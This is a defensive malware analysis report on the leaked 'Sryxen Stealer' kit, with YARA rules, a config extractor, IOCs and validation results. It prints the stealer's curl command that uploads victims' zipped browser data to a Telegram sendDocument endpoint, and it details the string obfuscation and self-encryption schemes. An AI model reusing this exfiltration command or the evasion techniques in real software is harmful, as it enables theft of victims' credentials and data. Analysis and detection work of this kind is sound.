# Sryxen Stealer (Rewrite) — family reference

Sryxen Stealer (Rewrite) is a **paid-source leak of a C++20 "SaaS-grade"
stealer kit**: a native x64 MSVC victim stub protected with `obfusheader.h`
compile-time string obfuscation plus VEH-based runtime self-encryption (SED),
exfiltrating through a **`curl.exe` + Telegram `sendDocument` shell-out**,
paired with a **Go web panel/builder** (gorilla/mux + sqlite, `:8080`) that
license-gates customers and MSBuild-compiles per-order stubs. The source
leak contains a **verified seller backdoor**: every customer build alerts the
seller with the buyer's Telegram bot token, chat ID, license and IP
("Sryxen Build Alert"). The corpus is **source-only** (146 files, no shipped
victim binary); the extractor implements the exact obfuscator math
(`enc[i] = plain[i] ^ ((key+i)&0xff)`, per-string key 1..255) to brute-force
recover `BOT_TOKEN`/`CHAT_ID` from compiled builds — fixture-validated.

## 1. Family overview

* **Lineage**: "Sryxen-Stealer-Rewrite" — a paid-source leak. The README is a
  farewell note by `@codepulze` ("account deleted soon") handing sales to
  **NyxEnigma (`t.me/NyxEnigma`)**; kit jokes reference the known backdoor
  ("if you want one without backdoors… buy the better version").
* **Versions covered**: the single "Rewrite" snapshot
  (`work/x/source-codes/sryxen-stealer-paid-source-main-7z`).
* **Language/runtime**:
  * **Victim stub**: native x64 C++ (MSVC 2022, MSBuild Release), no CRT
    dependency issues; strings obfuscated at compile time; optional external
    **Apostle.exe** packer (referenced, **not included** in the corpus).
  * **Web panel/builder**: Go (gorilla/mux, mattn/go-sqlite3) serving `:8080` —
    `/login`, `/validate_key`, `/admin/*` (license management), `/build`
    (compiles the stub per customer, returns `Built-<hex16>.exe`).
* **Components inventory** (corpus root
  `…/Sryxen-Stealer-Paid-Source-main/`):

| component | path | size | sha256 (16-hex prefix) |
|---|---|---|---|
| stub entry (config defines + exfil) | `Source/Sryxen-Stealer-Rewrite/Sryxen.cpp` | 4.5 KB | — |
| compile-time string obfuscation | `Source/…/obfusheader.h` (ac3ss0r) | 728 lines | — |
| runtime self-encryption (SED) | `Source/…/Segment_Encryption.h` | 201 lines | — |
| builder Go pkg (placeholder replace + MSBuild) | `build/build.go` | — | — |
| panel main (endpoints, sqlite keys.db) | `main.go` | 6 551 | `f00e2ac6a948…` |
| license crypto | `auth/auth.go` | 4 399 | — |
| seller backdoor alerts | `alerts/alerts.go` | 1 275 | `e9ce89911e4e…` |
| **RSA private key (operator artifact!)** | `private_key.pem` | 1 732 | `a66340ef1e60…` |
| RSA public key | `public_key.pem` | 460 | `f0b864343059…` |
| web templates | `web/templates/{login,dashboard,manage_keys}.html` | — | — |
| build request struct | `structs/structs.go` | 339 | `3a74099599cd…` |

Compiled stub file set (from the vcxproj): `Sryxen.cpp`,
`Bookmarks/Cookies/History/Passwords/Autofill/Gecko/Discord/Crypto/
Browser_Paths/asn1/base64/nss3/os/winapi_structs` + the anti-analysis cpps.
Dev-only (not compiled): `Memory.cpp`, `Entry_Decrypt.cpp`, `Process.cpp`,
`Helper.cpp`, `Tokens.cpp`, `core.cpp`, `Version.cpp`,
`Steam_Memory_Dumping.cpp`.

* **Capability set**: Chromium/Gecko browser theft (DPAPI + AES-GCM, nss3),
  Discord, crypto wallets, Mullvad VPN `.asar` injection payload fetched from
  `raw.githubusercontent.com`; anti-debug/anti-VM/anti-disassembly
  (Break_IDA_x64, anti-triage, `0x1F`-fill trick), VEH self-encryption.

## 2. Kit provenance

Ultimate-Stealer-Collection kit entry: the **paid-source leak** (source
tree only; no compiled stub, no Apostle packer). Provenance evidence in
corpus: the farewell README (`@codepulze` deleted; sales via `t.me/NyxEnigma`),
the in-code credit `OBF(L"get paid version at : t.me/NyxEnigma")`
(Mullvad.hpp:23), third-party credits for `obfusheader.h` by ac3ss0r
(`github.com/ac3ss0r/obfusheader.h`, in-corpus copy) and segment encryption
credited to "c5hcker on github". Panel stack: gorilla/mux, mattn/go-sqlite3,
`keys.db` license table. Nothing kit-authored (YARA/writeup/extractor)
shipped — all deliverables were re-derived by fresh static analysis; the
obfuscator algorithm was replicated from `obfusheader.h:523-525` and verified
on synthetic vectors, the RSA keypair consistency was verified with openssl on
the real PEM bytes.

## 3. Technical analysis

### Builder↔stub coupling (exact)

`build/build.go modifySourceFile()` performs two byte-replacements in
`Source/Sryxen-Stealer-Rewrite/Sryxen.cpp`:

```
#define CHAT_ID OBF("%HAT%")          →  #define CHAT_ID OBF("<chatID>")
#define BOT_TOKEN OBF("%BOT_TOKEN%") →  #define BOT_TOKEN OBF("<botToken>")
```

then `MSBuild Sryxen-Stealer-Rewrite.sln /p:Configuration=Release
/p:TargetName=Built-<hex16>` and restores the template. Panel `/build`
request JSON (structs.go): `{"license": str, "telegramBotToken": str,
"telegramChatID": str}`.

### Config storage

In the shipped victim PE, `CHAT_ID` and `BOT_TOKEN` are `OBF()` compile-time
encrypted literals (no plaintext webhook/URL anywhere), consumed at
`SendFileWithTelegram()` (Sryxen.cpp:168-171) to shell out:
`curl -F "chat_id=<ID>" -F "document=@\"<user>_SryxenRetrieved.zip\""
-F "caption=DIR: …" https://api.telegram.org/bot<TOKEN>/sendDocument`.
Zipping is done via `powershell Compress-Archive`.

### Crypto

| use | algorithm | key material (hex-exact) | verification |
|---|---|---|---|
| all stub strings incl. BOT_TOKEN/CHAT_ID | obfusheader.h `obfuscator<T,size,key>`: `enc[i] = plain[i] ^ ((key+i) & 0xff)`, key = `RND(1,255)` where `RND(Min,Max)=Min+CTimeSeed%(Max-Min+1)`, `CTimeSeed=(__COUNTER__+Σ__TIME__ digits)*2654435761u` | per-string per-build byte key baked as an immediate into the inlined `xord` decryptor | algorithm from obfusheader.h:523-525; brute-force math verified (`_w4b/sryxen_verify.py`) |
| runtime code self-encryption (SED) | XOR with 36-byte key; function bodies replaced by `0x1F` fill; restored via VEH `EXCEPTION_ILLEGAL_INSTRUCTION` handler; re-encrypted on return | `xor_key = "YwAYwAonvsgHUbnoYwAonvsgHUbnnvsgHUbn"` = `59 77 41 59 77 41 6f 6e 76 73 67 48 55 62 6e 6f 59 77 41 6f 6e 76 73 67 48 55 62 6e 6e 76 73 67 48 55 62 6e` | read from Segment_Encryption.h:10-16 (runtime-only; on-disk code is plain) |
| panel licenses | RSA-2048 PKCS#1v15, base64 (`EncryptLicense`/`DecryptLicense`) | PEM pair embedded via `go:embed` — **the private key ships in the panel given to buyers**; modulus `C2E5C06982E078A10C0EEE6CD72261C1…523153043157` (full hex in REPORT §7) | keypair consistency verified with openssl (DER(pubout(priv)) sha256 `055edf2d…` == DER(public_key.pem)) |
| Chromium/Gecko browser decryption | DPAPI master key + AES-GCM (v10/v11); nss3/gecko via asn1.cpp | per-victim | source read |

### Seller backdoor (verified in code)

Every customer build alerts the **seller** with the buyer's Telegram bot
token, chat ID, license and IP — `alerts.BuildAlert(…)` → "Sryxen Build
Alert" to hard-coded seller TG creds (redacted in this leak: token `"SIG"`,
chat `"MA"`). Any recovered real-world Sryxen panel must be treated as
containing **both** buyer-abuse credentials and this backdoor channel.

## 4. YARA suite — `rules/sryxen_suite.yar`

Two rules, both PE-guarded (`uint16(0) == 0x5A4D`):

| Rule | Weight | Confidence | Condition |
|---|---|---|---|
| `Sryxen_Suite` | 3 | high | `EndSED` (export name) ∨ 36-byte SED xor_key hex |
| `Sryxen_Suite_Support` | 1 | low | 2 of 5 supporting anchors |

Anchor table (anchors.json; FP-checked unique across the 8 W4-b families):

| anchor | context | weight |
|---|---|---|
| `EndSED` | dllexport'd SED terminator function name in the export table (Segment_Encryption.h:34, called at Sryxen.cpp:213) — semantically absurd elsewhere, cheap to match | 3 |
| `59 77 41 … 62 6e` (36-byte SED xor_key) | global `char[]` in `.data` (Segment_Encryption.h:10-14) | 3 — snippet-share risk noted (credit "c5hcker on github"); 0 hits across the wave corpus |
| `temp_login_data.sqlite` | browser DB staging filename (Browser_Paths.cpp:111, compiled) | 2 — pair with the next |
| `temp_cookies.sqlite` | Browser_Paths.cpp:112 | 2 |
| `Sryxen` | plain literal `find("Sryxen")` in GetDirectoryStructure (Sryxen.cpp:53,55) | 2 — short token, never a standalone gate |
| `%HAT%` | CHAT_ID template placeholder (Sryxen.cpp:30 + build.go) — **detects leaked/unbuilt source trees, not builds** | 2 |
| `Grabber Passed` | DEBUG_PRINT strings ("Discord Token Grabber Passed" etc.), `#ifdef _DEBUG`-gated | 1 — debug builds only |

**Lineage notes.** `work/demotion_log.json` has **no sryxen entry** — no
anchor was demoted by cross-family fires. Two deliberate exclusions/
quarantines are on record instead: (1) the `%BOT_TOKEN%` placeholder is
**shared with the tonyac2 builder script** as a generic placeholder and was
excluded from the anchor set outright (per anchors.json notes); (2) the
constant `2654435761` (`0x9E3779B9`) in the CTimeSeed code is a generic
Knuth constant and was excluded (analysis §6). FP matrix
(`work/fp_matrix.json`): **zero fires of either sryxen rule** — the corpus is
source-only and both rules are PE-guarded; the only incoming fire on our
corpus is `REDLINE_WALLET_PARSER_CONFIG` on
`Source/…/Crypto-Exfil.hpp` (generic RedLine wallet-list heuristic tripping
on the shared ecosystem target lists). The 36-byte SED key's snippet-share
risk is mitigated by the PE guard + the paired `EndSED`/sqlite anchors.

## 5. Extractor — `toolsrc/sryxenextractor` (binary: `extractors/Sryxen`)

```
Usage:   extractors/Sryxen <sample-path>
Output:  [Sryxen] progress lines on stdout
         Sryxen_extractor_output.json in the CWD
         KSEXTRACT:JSONFILE:<path> marker line
Exit:    0 = ran to completion (also for identified:false); 1 = operational failure
```

Go, stdlib + `toolsrc/grabberkit`. Static parse only — never executed, no
network, no writes outside the CWD JSON artifact. Two legs:

* **PE leg** (`runPE`) — **identification gate**: `EndSED` (ASCII/export
  scan) ∨ the 36-byte SED key bytes ∨ the
  `temp_login_data.sqlite`+`temp_cookies.sqlite` pair; a plain `Sryxen`
  literal alone is explicitly *not* a family gate. What it extracts:
  * **Known-plaintext delta scan** (`findOBF`) for the five documented exfil
    literals (`https://api.telegram.org/bot`, `/sendDocument`,
    `curl -F "chat_id=`, `_SryxenRetrieved.zip`,
    `powershell -Command Compress-Archive -Path "`) — at a true obfuscator
    blob, `d[i]-d[0] == i (mod 256)` where `d[i]=data[o+i]^plain[i]`, and
    the trailing NUL must decrypt cleanly; this both locates the blob and
    recovers its key. Results go to `config.obf_literals`.
  * **BOT_TOKEN/CHAT_ID brute force** over the whole image: keys 1..255 per
    the `RND(1,255)` range, with the first-plaintext-byte trick (only the
    10 keys `b^'0'..'9'` need testing per offset for token blobs) and
    early abort; validators `^\d{6,12}:[A-Za-z0-9_-]{30,60}$` (bot token)
    and `^-?\d{6,15}$` (chat id), NUL-terminated blobs only;
    `maximalHits` suppresses the offset-invariant shifted-suffix artifacts.
  * Variants: `built_sample` (token+chat or literals recovered) /
    `identified_no_config` (markers only — e.g. an Apostle-packed build
    hides the `.rdata` layout). SED key → crypto block with `key_hex`;
    EndSED → anti-analysis component.
* **Source leg** (`runSource`, variant `leaked_source`) — the corpus shape:
  `Sryxen.cpp` unbuilt template (`#define CHAT_ID OBF("%HAT%")` /
  `#define BOT_TOKEN OBF("%BOT_TOKEN%")` intact → config_notes documenting
  the build.go substitution vector), `build.go` builder source, or
  `Segment_Encryption.h` (xor_key + EndSED anti-analysis component).

JSON output shape: `tool, version, input{path,size,sha256}, family,
identified, variant, components[{type,detail}], config{fields{},
obf_literals[]}, config_notes, crypto[{scheme, key_hex, notes}],
iocs{telegram_tokens, telegram_chats, …}, notes`.

## 6. IOCs

| kind | value | source file |
|---|---|---|
| seller contact | `t.me/NyxEnigma` | README.md + Mullvad.hpp:23 (`OBF(L"get paid version at : t.me/NyxEnigma")`) |
| seller backdoor channel | "Sryxen Build Alert" → seller TG creds (token `"SIG"`, chat `"MA"` — redacted placeholders in the leak; real panels carry live creds exfiltrating every buyer's token) | alerts/alerts.go |
| **RSA-2048 private key** | operator artifact embedded in the panel (modulus `C2E5C06982E078A10C0EEE6CD72261C1…523153043157`); decrypts any future panel `keys.db`/license blobs | private_key.pem |
| exfil infra | `https://api.telegram.org/bot<token>/sendDocument` via `curl.exe` | Sryxen.cpp:168-171 |
| staging | `powershell Compress-Archive`, `<user>_SryxenRetrieved.zip` | Sryxen.cpp |
| injection payload | Mullvad `.asar` fetched from `raw.githubusercontent.com` | Mullvad.hpp |
| config-supplied | operator `telegramBotToken` / `telegramChatID` (per build) | panel /build JSON |

## 7. Validation record

From `work/validations/sryxen.json` (source-only kit — 146 files, only
`.cpp/.h/.go/.pem`; per spec rule 6 both legs validated):

* **Target**: `work/fix/sryxen/built_stub_fixture.exe` — a synthetic PE
  replica of the documented shipped-build shape (native x64 PE with `.edata`
  EndSED export + `.data` 36-byte SED key + sqlite pair + obfusheader
  blobs). **Exit 0, identified: true**; all markers hit; the 5 exfil
  literals located and keys recovered by the known-plaintext delta scan
  (keys 0x5D/0x71/0x12/0x0A/0xE4 as planted); **BOT_TOKEN blob recovered by
  the brute-force+regex vector exactly as planted** (key 0x9C, 48-char
  token `6153821909:AAH4xVK9dD3wYh8Jq2mN5pQrStUvWxYz12345`), CHAT_ID
  likewise (key 0x33, `-1001899234567`) — the same math as
  `_w4b/sryxen_verify.py`.
* Identification validated on **real leaked-source corpus files**:
  `Sryxen.cpp` (identified as `leaked_source`, `%HAT%`/`%BOT_TOKEN%`
  placeholders intact per the build.go vector), `Segment_Encryption.h`
  (36-byte SED xor_key + EndSED), `build.go` (placeholder-replacement
  builder source).
* **Negative controls**: `krysa-mini.exe` (real 13.2 MB PE) and the Go
  toolchain binary — not identified, exit 0. `go build` + `go vet` clean.

## 8. Limitations & known gaps

1. **No shipped victim binary in the corpus** — the OBF brute-force vector is
   proven on the algorithm replica and a synthetic PE fixture, not on a real
   `Built-*.exe`; the exact `.rdata` blob layout under MSVC 2022 (+ optional
   Apostle packer) is unverified. Confidence MEDIUM (anchors.json).
2. **Apostle.exe packer absent** — Apostle-packed builds are unknown; the
   extractor degrades to `identified_no_config` when the obfusheader blobs
   are hidden (documented behavior, not a tested vector).
3. **obfusheader `CFLOW_CONST_DECRYPTION=1`** wraps the decryptor in
   `int_proxy` junk — the key remains an immediate so the math holds, but the
   exact code shape may vary between builds.
4. **ICF/optimizer effects**: whether Release settings ever strip the plain
   `Sryxen` literal is assumed-not (the sqlite pair + export remain).
5. **Seller backdoor creds are placeholders in this leak** (`SIG`/`MA`) —
   the real seller TG token/chat id are unknown; treat any recovered panel
   as live dual-use infrastructure.
6. The leaked `private_key.pem` is the family's master license key — any
   future panel/license material is decryptable with it, but no live
   panel instance exists in the corpus to exercise that.
